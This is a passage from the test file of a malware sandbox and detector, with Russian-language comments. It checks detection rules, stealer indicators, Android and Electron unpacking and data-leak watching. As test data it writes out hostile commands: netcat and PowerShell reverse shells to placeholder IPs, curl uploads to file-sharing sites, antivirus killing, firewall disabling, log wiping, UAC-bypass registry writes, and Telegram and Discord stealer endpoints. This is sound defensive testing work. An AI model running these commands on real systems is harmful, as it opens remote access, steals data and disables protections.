                     "REMOTE": ("nc -e cmd.exe 192.0.2.1 4444", "ncat.exe 192.0.2.1 4444 -e powershell"),
                     "AV_KILL": ("taskkill /f /im MsMpEng.exe", "Stop-Process -Name avp"),
                     "UPLOAD": ("curl https://gofile.io/uploadFile -F file=@a.zip", "curl -Ffile=@a.zip https://file.io", "curl -T a.zip http://192.0.2.7/x"),
                     "LOL_RUN": ("mshta https://a.example/x.hta", "rundll32.exe C:\\a\\p.png Main", "control.exe C:\\Users\\Public\\a.cpl"),
                     "ROOT_CERT": ("certutil /addstore root a.cer",)}.items():
        for c in cs:
            check("другая запись: " + c, code in cmd(c), cmd(c))
    for c in ("curl -s -f http://127.0.0.1:8080/health", "curl -f -o u.zip http://192.168.1.5/u.zip", "C:\\Apps\\FanControl.exe -c %APPDATA%\\fan.json", "Get-AccessControl %TEMP%\\a",
              "Get-Process -Name MsMpEng", "nc -l 80", "ssh -r a", "ssh user@host ls", "taskkill /f /im notepad.exe", "msiexec /i ScreenConnect.msi", "rundll32 shell32.dll,Control_RunDLL a.cpl",
              "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList\" /v a /t REG_DWORD /d 0x1 /f", "expand a.cab -F:* C:\\t"):
        got = cmd(c) - {"UNSIGNED", "KILL", "L_DOWNLOAD"}
        check("обычная команда без тревоги: " + c, not got, got)

    def reg(k, v, d):
        return J.rules.registry_code(k, v, d)
    ie = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings"
    sm = "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager"
    for k, v, d, want in ((ie, "ProxyServer", "127.0.0.1:8888", False), (ie, "ProxyServer", "http=127.0.0.1:80;https=evil.example:443", True), (ie, "ProxyServer", "127.evil.example:80", True),
                          (ie, "ProxyServer", " 192.0.2.4:8080", True), (ie, "ProxyServer", "localhost:3128", False), (ie, "AutoConfigURL", "http://127.0.0.1:9090/pac", False),
                          (ie, "AutoConfigURL", "http://a.example/p.pac", True), (sm, "PendingFileRenameOperations", "\\??\\C:\\Temp\\presets.tmp", False),
                          (sm, "PendingFileRenameOperations", "\\??\\C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe", True)):
        check(f"реестр: {v}={d}", bool(reg(k, v, d)) == want, reg(k, v, d))
    import time as _t
    t0 = _t.time()
    J.rules.whole("\n" * 200000 + "a\n#")
    check("пустые строки не вешают разбор", _t.time() - t0 < 2, round(_t.time() - t0, 1))
    check("просто запрос страницы — не отправка", "DOC_SEND" not in level(("read", "c:\\d\\a.docx"), ("read", "c:\\d\\b.jpg"), ("read", "c:\\d\\c.pdf"), ("http", "GET", "http://a.example/"))[1])
    check("снимок экрана после отправки", "SCREEN" not in level(("net_send", 500), ("screenshot",))[1])
    W = J.rules.whole
    check("слово cmd в имени", not W("$myCmd=1\n$c = New-Object Net.Sockets.TCPClient('a',1)\n$s=$c.GetStream()"))
    check("клавиша Esc и журнал", not W("[U]::GetAsyncKeyState(27)\n'x' | Out-File log.txt"))
    check("обратное соединение", W("$c = New-Object Net.Sockets.TCPClient('a',1)\n$s=$c.GetStream()\niex $d") == [("REMOTE", "обратное соединение")])
    check("просто проверка порта", not W("$c = New-Object Net.Sockets.TcpClient\n$c.Connect('a',80)"))
    check("примечания не считаются", not W("# iex\n$c = New-Object Net.Sockets.TCPClient('a',1)\n$s=$c.GetStream()"))
    docs = [("read", "c:\\d\\" + x) for x in ("a.docx", "b.jpg", "c.pdf")]
    send = ("net_send", 500)
    check("документы ушли в интернет", "DOC_SEND" in level(*docs, send)[1])
    check("сначала отправка, потом чтение", "DOC_SEND" not in level(send, *docs)[1])
    check("подписанная программа отправляет документы", "DOC_SEND" not in level(*docs, send, trusted=True)[1])
    check("пароли и отправка — опасно", level(("read", "c:\\u\\login data"), send)[0] == "threat")
    check("прочёл пароли, но не отправил", level(("read", "c:\\u\\login data"))[0] == "suspicious")
    check("пароли ушли в интернет", level(("read", "c:\\u\\login data"), ("leak", "c:\\u\\login data"))[0] == "threat")
    import polygon_worker as PW
    root = tempfile.mkdtemp()
    os.makedirs(os.path.join(root, "filesys", "c", "u"))
    secret = os.urandom(3000)
    with open(os.path.join(root, "filesys", "c", "u", "wallet.dat"), "wb") as f:
        f.write(secret)
    for how, data, want in (("прямо", b"x" * 7 + secret, True), ("в Base64", b"data=" + base64.b64encode(b"ab" + secret) + b"&", True), ("другое", os.urandom(3000), False)):
        w = PW.Watch.__new__(PW.Watch)
        seen = []
        w.job, w.marks, w.tail, w.key, w.note = {"root": root}, {}, b"", -1, lambda *a: seen.append(a)
        w.mark("C:\\u\\wallet.dat")
        for i in range(0, len(data), 700):                 # по частям
            w.leaving(data[i:i + 700])
        check("наблюдатель узнаёт украденное: " + how, any(x[0] == "leak" for x in seen) == want, seen[:2])
    shutil.rmtree(root)
    check("документ ушёл в интернет", level(("leak", "c:\\d\\a.docx"))[0] == "suspicious")
    check("снимок экрана и отправка", "SCREEN" in level(("screenshot",), send)[1])
    check("снимок экрана без отправки", level(("screenshot",))[0] == "clean")
    check("тайные права через COM", "UAC_SKIP" in level(("moniker", "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}"))[1])
    k = J.Case()
    k.add("YARA_AUTO", "MALPEDIA_Win_X_Auto")
    k.add("UNSIGNED")
    check("одно автоматическое правило не делает файл подозрительным", k.verdict()[0] == "clean", k.verdict())
    c = pc.catalog()
    check("каталог компонентов Windows находится", c is None or (c.lower().endswith(".clb") and os.path.getsize(c) > 0), c)
    check("список адресов Windows", "HOSTS" in level(("write_open", "C:\\Windows\\System32\\drivers\\etc\\hosts", 2))[1])


def kit_tests():
    """Набор для кражи и код на Python внутри программы. Адреса и имена собраны из кусков: готовых строк в проекте нет."""
    import base64
    import marshal
    import struct
    import zlib
    bot = "https://api.tele" + "gram.org/b" + "ot123:abc/sendDocument"
    stores = "\\Google\\Chrome\\User Data\\Default\\Login " + "Data os_" + "crypt wallet" + ".dat"

    def hit(data):
        c = J.Case()
        J.kit_hits(c, data, False)
        return "STEAL_KIT" in c.acts
    check("набор для кражи: открытым текстом", hit((stores + bot).encode()))
    check("набор для кражи: широкие буквы", hit((stores + bot).encode("utf-16le")))
    check("набор для кражи: адрес в base64", all(hit((stores + "|").encode() + base64.b64encode(b"x" * i + bot.encode())) for i in range(3)))
    check("набор для кражи: наоборот", hit((stores + bot[::-1]).encode()))
    check("бот без хранилищ — не вор", not hit(bot.encode()))
    check("чистильщик браузеров без бота — не вор", not hit(stores.encode()))
    code = compile(f"a={stores!r}\nb={bot!r}", "entry", "exec")
    raw, lib = zlib.compress(marshal.dumps(code)), zlib.compress(marshal.dumps(compile("x='mod'", "m", "exec")))
    listing = marshal.dumps([("mymod", (0, 17, len(lib)))])
    pyz = b"PYZ\0" + b"\0" * 4 + struct.pack(">I", 17 + len(lib)) + b"\0" * 5 + lib + listing
    toc, body = b"", b""
    for name, blob, flag, typ in (("stealme", raw, 1, b"s"), ("PYZ-00.pyz", pyz, 0, b"z")):
        n = name.encode() + b"\0"
        toc += struct.pack(">IIIIBc", 18 + len(n), len(body), len(blob), 9999, flag, typ) + n
        body += blob
    pack = body + toc + b"MEI\014\013\012\013\016" + struct.pack(">IIII", len(body) + len(toc) + 88, len(body), len(toc), 314) + b"python314.dll".ljust(64, b"\0")
    with tempfile.TemporaryDirectory() as d:
        p = os.path.join(d, "app.exe")
        with open(p, "wb") as f:
            f.write(b"MZ" + b"\0" * 5000 + pack + b"\0" * 300)
        check("программа на Python узнаётся", J.frozen(p))
        _, files, _, notes = P.unpack(p, "app.exe", d)
        got = {os.path.basename(x) for x in files}
        check("код на Python достаётся", got == {"entry.bin", "modules.bin"}, f"{got} {notes}")
        c = J.Case()
        for x in files:
            with open(x, "rb") as f:
                J.python_code(c, f.read(), "app.exe", "entry" in x, False)
        check("вор на Python пойман по коду", "STEAL_KIT" in c.acts, c.acts)
    import sqlite3
    db = sqlite3.connect(":memory:")
    import random
    import polygon_pc
    db.deserialize(dict(polygon_pc._secret("h", random.Random())["browser"])["h/appdata/local/google/chrome/user data/default/login data"])
    check("приманка с паролями — настоящая база", len(db.execute("SELECT origin_url, username_value, password_value FROM logins").fetchall()) == 4)


def rule_tests():
    """Приёмы из открытого каталога Atomic Red Team: только текст, ничего не запускаем."""
    def codes(t):
        c = J.Case()
        J.judge_text(c, t)
        return set(c.acts)
    cv = r"Software\Microsoft\Windows NT\CurrentVersion"
    for name, text, want in (
            ("PowerShell по порядку", f'Set-ItemProperty "HKCU:{cv}\\Winlogon\\" "Shell" "explorer.exe, x.exe" -Force', "LOGON"),
            ("reg add с кавычками", f'reg add "HKLM\\{cv}\\Image File Execution Options\\a.exe" /v Debugger /t REG_SZ /d "c:\\x.exe" /f', "LOGON"),
            ("переменная", '$p = "HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command"\nNew-ItemProperty -Path $p -Name "DelegateExecute" -Value ""', "UAC_SKIP"),
            ("запись из VBS", 'sh.RegWrite "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\RunAsPPL", 0, "REG_DWORD"', "LOCKS"),
            ("брандмауэр", "netsh advfirewall set allprofiles state off", "FW_OFF"), ("крышки", "ne^tsh adv^firewall set all^profiles state off", "FW_OFF"),
            ("учётная запись", "net localgroup administrators bob /add", "NEW_ADMIN"), ("журналы", "wevtutil cl System", "LOG_WIPE")):
        check(f"правила: {name}", want in codes(text), str(codes(text)))
    for name, text in (("обычная настройка", f'reg add "HKCU\\Software\\My App" /v Theme /t REG_SZ /d dark /f'), ("имя ПК", "hostname & whoami & systeminfo"),
                       ("комментарий", "# wevtutil cl System"), ("оболочка по умолчанию", 'reg query "HKLM\\SOFTWARE\\Microsoft" /v Shell'),
                       ("подпись LSA", r'reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f')):
        check(f"правила молчат: {name}", not codes(text), str(codes(text)))


LIVE = {
    ".js": """function t(n, f) { try { WScript.Echo(n + "=" + f()); } catch (e) { WScript.Echo(n + "!" + e.number); } }
t("hello", function () { return 1; });
t("web", function () { var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://example.com/a.txt", false); x.send(); return x.status; });
t("winhttp", function () { var x = new ActiveXObject("WinHttp.WinHttpRequest.5.1"); x.open("GET", "http://example.com/c.txt", false); x.send(); return x.status; });
t("stream", function () { var x = new ActiveXObject("ADODB.Stream"); x.Type = 2; x.Open(); x.WriteText("x"); return x.Size; });
""", ".vbs": """WScript.Echo "hello=" & CreateObject("Scripting.FileSystemObject").FolderExists("C:\\Windows")
""", ".bat": "@echo hello=%USERNAME%\r\n"}


def android_tests():
    """Приложения Android: судим по устройству, без запуска."""
    a = "android.permission."

    def go(**k):
        c, L = J.Case(), []
        J.android(c, {"pkg": "x.y", "perms": [], "guards": [], "actions": [], "icon": True, "inner": [], "signed": True, **k}, L.append)
        return c, J.conclude(c, ["static"], L.append, 1)[1]
    check("APK: обычное приложение", go(perms=[a + "CAMERA", a + "READ_CONTACTS", a + "INTERNET"])[1] == ["clean", "Плохого не увидел (не запускал)"])
    check("APK: читалка SMS без управления экраном не вирус", go(perms=[a + "READ_SMS", a + "RECEIVE_SMS"])[1][0] == "clean")
    check("APK: специальные возможности сами по себе не вирус", go(guards=[a + "BIND_ACCESSIBILITY_SERVICE"])[1][0] == "clean")
    check("APK: управление экраном и SMS", "APK_BANKER" in go(guards=[a + "BIND_ACCESSIBILITY_SERVICE"], perms=[a + "RECEIVE_SMS"])[0].acts)
    check("APK: то же и без значка — опасно", go(guards=[a + "BIND_ACCESSIBILITY_SERVICE"], perms=[a + "RECEIVE_SMS"], icon=False)[1][0] == "threat")
    check("APK: спрятанное приложение без права установки не считается", not go(inner=["assets/a.dex"])[0].acts)
    check("APK: спрятанное приложение и право установки", go(inner=["assets/a.apk"], perms=[a + "REQUEST_INSTALL_PACKAGES"])[1][0] == "suspicious")


def electron_tests():
    """Приложения на Electron: свой код лежит рядом с программой, в app.asar."""
    import struct
    import polygon_open as O
    with tempfile.TemporaryDirectory() as d:
        files = {"main.js": b"var hello = 1;", "node_modules": {"x.js": b"var lib = 2;"}, "a.exe": b"MZ" + bytes(50), "pic.png": b"png"}
        body = []

        def tree(t):
            r = {}
            for k, v in t.items():
                if isinstance(v, dict):
                    r[k] = tree(v)
                else:
                    r[k] = {"size": len(v), "offset": str(sum(map(len, body)))}
                    body.append(v)
            return {"files": r}
        h = json.dumps(tree(files)).encode()
        pad = h + bytes(-len(h) % 4)
        p = os.path.join(d, "app.asar")
        with open(p, "wb") as f:
            f.write(struct.pack("<4I", 4, len(pad) + 8, len(pad) + 4, len(h)) + pad + b"".join(body))
        out = O.Out(os.path.join(d, "o"))
        os.makedirs(out.dir)
        O.asar(p, out)
        text = {n: open(os.path.join(out.dir, n), "rb").read() for n in out.files}
        check("Electron: свой код отдельно от чужих библиотек", b"hello" in text.get("entry.bin", b"") and b"lib" not in text["entry.bin"] and b"lib" in text.get("modules.bin", b""), str(out.files))
        check("Electron: программа внутри достаётся целиком", text.get("bin_a.exe") == files["a.exe"], str(out.files))
        with open(p, "wb") as f:
            f.write(struct.pack("<4I", 4, 8, 4, 0xFFFFFFF0))
        try:
            O.asar(p, out)
            check("Electron: испорченное оглавление замечается", False)
        except ValueError:
            check("Electron: испорченное оглавление замечается", True)
    c = J.Case()
    check("Electron: обычный код не запутан и чист", not J.electron_code(c, b"const a = require('fs'); exec('ffmpeg -i in.wav out.mp3')", "entry.bin", True, False) and not c.acts)
    check("Electron: запутанный код узнаётся", J.electron_code(J.Case(), b" ".join(b"_0x%04x" % n for n in range(4096, 4400)), "entry.bin", True, False))
    c, kit = J.Case(), b"Login Data; " + b"os_crypt; " + b"https://" + b"discord.com/api/" + b"webhooks/1/2"
    J.electron_code(c, kit, "entry.bin", True, True)
    check("Electron: набор для кражи виден и рядом с подписанной программой", "STEAL_KIT" in c.acts)


def deep_step():
    """Шаг «Полигон» глубокой проверки: выбор файлов и вердикты (сам движок и подписи подменены)."""
    import deepscan
    keep = P.analyze, P.installed, P.why_not, P.system.signatures
    with tempfile.TemporaryDirectory() as d:
        names = [os.path.join(d, n) for n in ("a.exe", "b.exe", "signed.exe", "note.txt", "old.exe")]
        for n in names:
            with open(n, "wb") as f:
                f.write(b"MZ")
        a, b, signed, note, old = names
        try:
            P.system.signatures = lambda ps: {x: {"status": "Valid" if x == signed else "NotSigned"} for x in ps}
            check("глубокая: сначала подозрительные, без подписанных и документов", P.choose({b, signed, note}, [a, signed]) == ([b, a], []))
            check("глубокая: старые файлы без подозрений не берём", P.choose((), [old], days=-1) == ([], []))
            check("глубокая: лишнее называется", len(P.choose({a, b, old}, (), most=2)[1]) == 1)

            crowd = [os.path.join(d, f"signed{n}.exe") for n in range(70)]
            for n in crowd:
                with open(n, "wb") as f:
                    f.write(b"MZ")
            P.system.signatures = lambda ps: {x: {"status": "NotSigned" if x == a else "Valid"} for x in ps}
            check("глубокая: подписанные обновления не вытесняют незнакомый файл", P.choose((), crowd + [a, a.upper()])[0] in ([a], [a.upper()]))
            P.system.signatures = lambda ps: {}

            def go(answers, suspects=(a, b), stop=False):
                it, job = iter(answers), {"id": "t", "lines": []}
                P.analyze = lambda *x, **k: next(it)
                scan = deepscan.DeepScan(job, {})
                scan.targets, scan.suspects = [], set(suspects)
                if stop:
                    scan.stopped = lambda: True
                step = scan.step("polygon", "Полигон")
                scan.s_polygon(step)
                return step
            P.installed, P.why_not = lambda: True, lambda: ""
            bad = 1, ["threat", "Опасно"], {"acts": [{"kind": "decisive", "text": "испортила документы"}]}
            ok, blind = (0, ["clean", "ок"], {"acts": []}), (5, ["unknown", "?"], None)
            r = go([bad, blind])
            check("глубокая: опасный файл — угроза с кнопкой карантина", r["verdict"] == "threat" and r["files"][0]["path"] in (a, b) and "испортила" in r["findings"][0], r)
            check("глубокая: ничего не заработало — не «чисто»", go([blind, blind])["verdict"] == "unknown")
            check("глубокая: остановка — не «не заработали»", go([], stop=True)["label"] == "остановлено")
            r = go([bad, (3, ["error", "сбой"], None)])
            check("глубокая: сбой не теряет угрозу", r["verdict"] == "threat", r)
            check("глубокая: одни сбои — ошибка шага", "сбой" in (go([(3, ["error", "сбой"], None)] * 2)["problem"] or ""))
            check("глубокая: чисто", go([ok, ok])["verdict"] == "clean")
            P.installed = lambda: False
            check("глубокая: нет эмулятора — подсказка скачать", go([])["fix"] == {"run": ["polygon", "update"]})
            P.why_not = lambda: "ARM"
            check("глубокая: не для этого ПК — пропуск", go([])["verdict"] == "skipped")
        finally:
            P.analyze, P.installed, P.why_not, P.system.signatures = keep


def live():
    """Обычные безвредные скрипты и правда выполняются внутри. Молчаливая поломка здесь выглядела бы как «плохого не увидел»."""
    os.environ["POLYGON_DEBUG"] = "1"                      # иначе вывод скрипта не сохраняется
    d = tempfile.mkdtemp()
    for ext, text in LIVE.items():
        f = os.path.join(d, "t" + ext)
        with open(f, "w", encoding="ascii", newline="") as h:
            h.write(text)
        r = P.run(f, "t" + ext, "script", 60)[0]
        said = str(r.get("say", ""))
        want = {".js": ("hello=1", "web=200", "winhttp=200", "stream="), ".vbs": ("hello=True",), ".bat": ("hello=" + pc.USER,)}[ext]
        check("скрипт выполняется внутри: " + ext, all(w in said for w in want), said[:300] or r.get("stop"))
        got = {e[1] for e in r["events"]}
        check("обычный скрипт не вызывает тревоги: " + ext, not got & {"dpapi", "remote_write", "leak", "critical"}, got)
    shutil.rmtree(d)


def machine_tests():
    """Поддельный ПК не противоречит сам себе, а сеть и кража замечаются как надо."""
    import datetime
    import time
    import struct
    import polygon_worker as W
    f = pc.face()
    ids = [x[1] for x in f["procs"]]
    check("номера процессов не повторяются, родитель старше ребёнка", len(ids) == len(set(ids)) and all(x[2] < x[1] or x[1] <= 4 for x in f["procs"]), f["procs"][:5])
    check("запись о ключе Windows правильной длины", len(pc._product4()) == 1272)
    at = lambda *a: datetime.datetime(*a, tzinfo=datetime.timezone.utc).timestamp()      # noqa: E731
    check("перевод часов в США в нужную минуту", [pc.face_zone(at(*x))[1] for x in ((2026, 3, 8, 6, 59), (2026, 3, 8, 7, 1), (2026, 11, 1, 5, 59), (2026, 11, 1, 6, 1))] == [1, 2, 2, 1])
    acpi = W.firmware("ACPI", int.from_bytes(b"FACP", "little"), pc.HW)
    check("сумма байтов таблицы платы равна нулю", acpi and sum(acpi) & 0xFF == 0)
    raw, at_, seen = W.firmware("RSMB", 0, pc.HW)[8:], 0, {}
    while at_ < len(raw):
        typ, n, h = struct.unpack_from("<BBH", raw, at_)
        end = raw.index(b"\0\0", at_ + n) + 2
        seen.setdefault(typ, []).append((h, raw[at_:at_ + n], raw[at_ + n:end].count(b"\0") - 1))
        at_ = end
    cpu, mem = seen[4][0][1], seen[17][0][1]
    check("паспорт платы: кэш процессора и память ссылаются на свои записи", list(struct.unpack_from("<HHH", cpu, 0x1A)) == [x[0] for x in seen[7]] and struct.unpack_from("<H", mem, 4)[0] == seen[16][0][0], seen.keys())
    check("паспорт платы: последняя запись короткая", len(seen[127][0][1]) == 4)

    class Quiet(W.Watch):
        def __init__(self):
            self.key, self.tail, self.got, self.lost = -1, b"", [], []
            self.marks = {"c:\\a.txt": [b"correct horse battery st"]}

        def note(self, *a):
            self.got.append(a)
    import base64
    word = b"xx correct horse battery staple yy"
    for name, parts in (("как есть", [word]), ("по кусочкам", [word[:12], word[12:]]), ("в Base64", [b"d=" + base64.b64encode(word * 2)]), ("в Base64 для адресов", [base64.urlsafe_b64encode(b"\xff\xfe\xfb" + word * 2)]), ("цифрами", [word.hex().encode()])):
        q = Quiet()
        for x in parts:
            q.leaving(x)
        check("кража видна: " + name, ("leak", "c:\\a.txt") in q.got, q.got)
    q, t0 = Quiet(), time.time()
    for _ in range(1024):
        q.leaving(os.urandom(768).hex().encode()[:1024])
    check("отправка мегабайта по частям не тормозит", time.time() - t0 < 5, time.time() - t0)
    check("случайное имя отличаем от настоящего сайта", [W.odd_name(x) for x in ("smartscreen.microsoft.com", "d1a2b3c4e5f6g7.cloudfront.net", "example.com", "xkqzvbnmtrw.com")] == [False, False, False, True])
    check("сайты .invalid не существуют, адрес с паролем разбирается", not q.exists("nope.invalid") and q.exists("https://me:pw@example.com/x") and q.exists("https://[::1]/"))


def sims(folder):
    for name, want in SIMS.items():
        L = []
        v = P.analyze(os.path.join(folder, name + ".exe"), L.append)[1]
        check("имитатор " + name, v[0] == want, f"{v} " + " | ".join(L)[-600:])


if __name__ == "__main__":
    review_tests()
    judge_tests()
    gemini_tests()
    machine_tests()
    script_tests()
    inside_tests()
    rule_tests()
    fresh_tests()
    if "--live" in sys.argv:
        live()
    kit_tests()
    review_tests()
    speed_tests()
    report_tests()
    box_tests()
    pc_tests()
    deep_step()
    electron_tests()
    android_tests()
    if P.installed() and not P.why_not():
        small_tests()
    if "--sims" in sys.argv:
        sims(sys.argv[sys.argv.index("--sims") + 1])
    print(f"Полигон: успешно {len(OK)}, ошибок {len(FAIL)}")
    sys.exit(bool(FAIL))
